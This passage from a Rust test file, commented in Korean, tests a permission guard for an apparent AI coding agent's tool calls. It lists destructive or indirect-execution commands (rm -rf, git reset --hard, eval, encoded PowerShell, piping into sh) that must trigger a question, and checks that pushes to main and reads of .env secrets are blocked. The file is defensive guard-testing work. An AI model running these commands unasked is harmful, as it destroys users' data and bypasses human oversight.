    for command in [
        "rm -rf build",
        "Remove-Item -Recurse dist",
        "git push origin fit/sess-1",
        "git reset --hard HEAD~1",
        "git clean -fd",
        "git checkout -- src/lib.rs",
        "git restore src/lib.rs",
        "git branch -D old",
        "git stash drop",
        "git clone https://example.com/repo.git",
        "git config --global user.name x",
        "npm install left-pad",
        "npm i",
        "pnpm add zod",
        "yarn",
        "pip install requests",
        "python -m pip install requests",
        "cargo install ripgrep",
        "npx create-thing",
        "curl https://example.com",
        "wget https://example.com/a.zip",
        "Invoke-WebRequest https://example.com",
        "sudo make install",
        "chmod +x run.sh",
        "taskkill /F /IM node.exe",
        "kill 1234",
        "eval \"$CMD\"",
        "echo rm | sh",
        "bash -c \"rm -rf x\"",
        "powershell -EncodedCommand AAA",
        "find . -name '*.tmp' -delete",
        "echo $(whoami)",
        "ls | xargs rm",
        "node build.js && rm -rf dist",
    ] {
        assert!(auto_ask_reason(command).is_some(), "물어야 한다: {command}");
    }
    for command in [
        "node build.js",
        "python scripts/gen.py",
        "bash build.sh",
        "mv a.txt b.txt",
        "cp a.txt b.txt",
        "echo hi > out.txt",
        "npm run build",
        "npm test",
        "git add -A",
        "git commit -m \"rm old files\"",
        "git checkout -b fit/feature",
        "git restore --staged src/lib.rs",
        "git branch",
        "git stash",
        "git reset HEAD src/lib.rs",
        "git fetch origin",
        "bash -c \"node build.js\"",
        "sed -i 's/a/b/' src/lib.rs",
        "mkdir -p out/logs",
        "touch out/done",
    ] {
        assert_eq!(auto_ask_reason(command), None, "대신 허락: {command}");
    }
    let reason = auto_ask_reason("npm install left-pad").unwrap();
    assert!(reason.contains("설치"), "{reason}");
}

/// 브랜치 하나가 있는 임시 git 저장소.
fn git_repo(branch: &str) -> tempfile::TempDir {
    let repo = tempfile::TempDir::new().unwrap();
    let git = |args: &[&str]| {
        let status = Command::new("git")
            .arg("-C")
            .arg(repo.path())
            .args(args)
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .unwrap();
        assert!(status.success(), "git {args:?}");
    };
    git(&["init", "-q", "-b", branch]);
    repo
}

#[test]
fn 현재_브랜치가_main이면_대상을_적지_않은_push도_막는다() {
    let repo = git_repo("main");
    let root = repo.path().to_path_buf();
    let in_repo = |command: &str| {
        check(
            &json!({
                "hook_event_name": "PreToolUse",
                "tool_name": "Bash",
                "tool_input": { "command": command },
                "cwd": root.to_string_lossy(),
            }),
            &root,
        )
    };
    let repo_path = root.to_string_lossy().replace('\\', "/");
    for command in [
        "git push".to_string(),
        "git push origin".to_string(),
        "git push -u origin HEAD".to_string(),
        "git push --all origin".to_string(),
        format!("git -C \"{repo_path}\" push"),
        format!("cd \"{repo_path}\" && git push"),
        "bash -c \"git push\"".to_string(),
    ] {
        let reason = in_repo(&command).unwrap_or_else(|| panic!("막아야 한다: {command}"));
        assert!(reason.contains("main"), "{reason}");
    }

    let status = Command::new("git")
        .arg("-C")
        .arg(&root)
        .args(["symbolic-ref", "HEAD", "refs/heads/fit/sess-1"])
        .status()
        .unwrap();
    assert!(status.success());
    for command in [
        "git push",
        "git push -u origin HEAD",
        "git push origin fit/sess-1",
    ] {
        assert_eq!(in_repo(command), None, "세션 브랜치에서는 된다: {command}");
    }
}

/// 세션 hook 주소까지 넘겨 `fit guard`를 돌린다 (세션 권한 모드는 주소의 세션 ID로 찾는다).
fn run_guard_for_session(data: &Path, flags: &[&str], session: &str, payload: &Value) -> String {
    let url = format!("http://127.0.0.1:9/api/hooks/{session}");
    let worktree = worktree().to_string_lossy().into_owned();
    let mut args = vec!["guard"];
    args.extend_from_slice(flags);
    args.extend_from_slice(&[&worktree, &url, "tok"]);
    let mut child = Command::new(env!("CARGO_BIN_EXE_fit"))
        .args(&args)
        .env("LOCALAPPDATA", data)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(payload.to_string().as_bytes())
        .unwrap();
    let output = child.wait_with_output().unwrap();
    assert!(output.status.success(), "fit guard는 항상 0으로 끝난다");
    String::from_utf8_lossy(&output.stdout).into_owned()
}

#[test]
fn fit_guard는_세션_권한_모드를_도구_호출마다_새로_읽고_전체_액세스면_cli의_허락_요청도_허락한다() {
    let data = tempfile::TempDir::new().unwrap();
    let sessions = data.path().join("FIT").join("sessions");
    fs::create_dir_all(&sessions).unwrap();
    let session = "sess-mode01";
    let set_mode = |mode: &str| {
        fs::write(
            sessions.join(format!("{session}.json")),
            json!({ "id": session, "permissionMode": mode }).to_string(),
        )
        .unwrap();
    };
    let decision_with = |flags: &[&str], payload: &Value| -> String {
        let out = run_guard_for_session(data.path(), flags, session, payload);
        if out.trim().is_empty() {
            return String::new();
        }
        let reply: Value = serde_json::from_str(out.trim()).unwrap();
        let specific = &reply["hookSpecificOutput"];
        specific["permissionDecision"]
            .as_str()
            .or(specific["decision"]["behavior"].as_str())
            .unwrap_or_default()
            .to_string()
    };
    let decision = |payload: &Value| decision_with(&[], payload);
    let remove = tool("Bash", json!({ "command": "rm -rf build" }));
    let write = tool(
        "Write",
        json!({ "file_path": inside("src/lib.rs"), "content": "x" }),
    );
    let mut asked = tool("WebFetch", json!({ "url": "https://example.com" }));
    asked["hook_event_name"] = "PermissionRequest".into();

    // 저장된 세션이 없으면 기본(편집 허용)
    assert_eq!(decision(&remove), "ask");
    assert_eq!(decision(&write), "allow");
    assert_eq!(decision(&asked), "", "기본 모드는 사람이 터미널에서 답한다");
    assert_eq!(
        decision_with(&["--no-wait"], &asked),
        "deny",
        "사람을 기다리지 않는 세션은 거절"
    );

    set_mode("ASK");
    assert_eq!(decision(&write), "ask");

    // 돌고 있는 세션도 다음 도구 호출부터 바로 (hook이 호출마다 세션 파일을 읽는다)
    set_mode("FULL");
    assert_eq!(decision(&remove), "allow");
    assert_eq!(decision(&asked), "allow");
    assert_eq!(
        decision_with(&["--no-wait"], &asked),
        "allow",
        "전체 액세스면 사람을 기다리지 않는 세션도 허락"
    );
    assert_eq!(
        decision(&tool("Bash", json!({ "command": "git push origin main" }))),
        "deny",
        "전체 액세스에서도 main push는 막는다"
    );
    let mut secret = tool("Read", json!({ "file_path": inside(".env") }));
    secret["hook_event_name"] = "PermissionRequest".into();
    assert_eq!(
        decision(&secret),
        "deny",
        "허락 요청이어도 비밀 파일은 막는다"
    );

    set_mode("AUTO");
    assert_eq!(decision(&remove), "ask");
    assert_eq!(
        decision(&tool("Bash", json!({ "command": "node build.js" }))),
        "allow"
    );

    set_mode("이상한 값");
    assert_eq!(decision(&remove), "ask", "읽을 수 없으면 기본 모드");
}
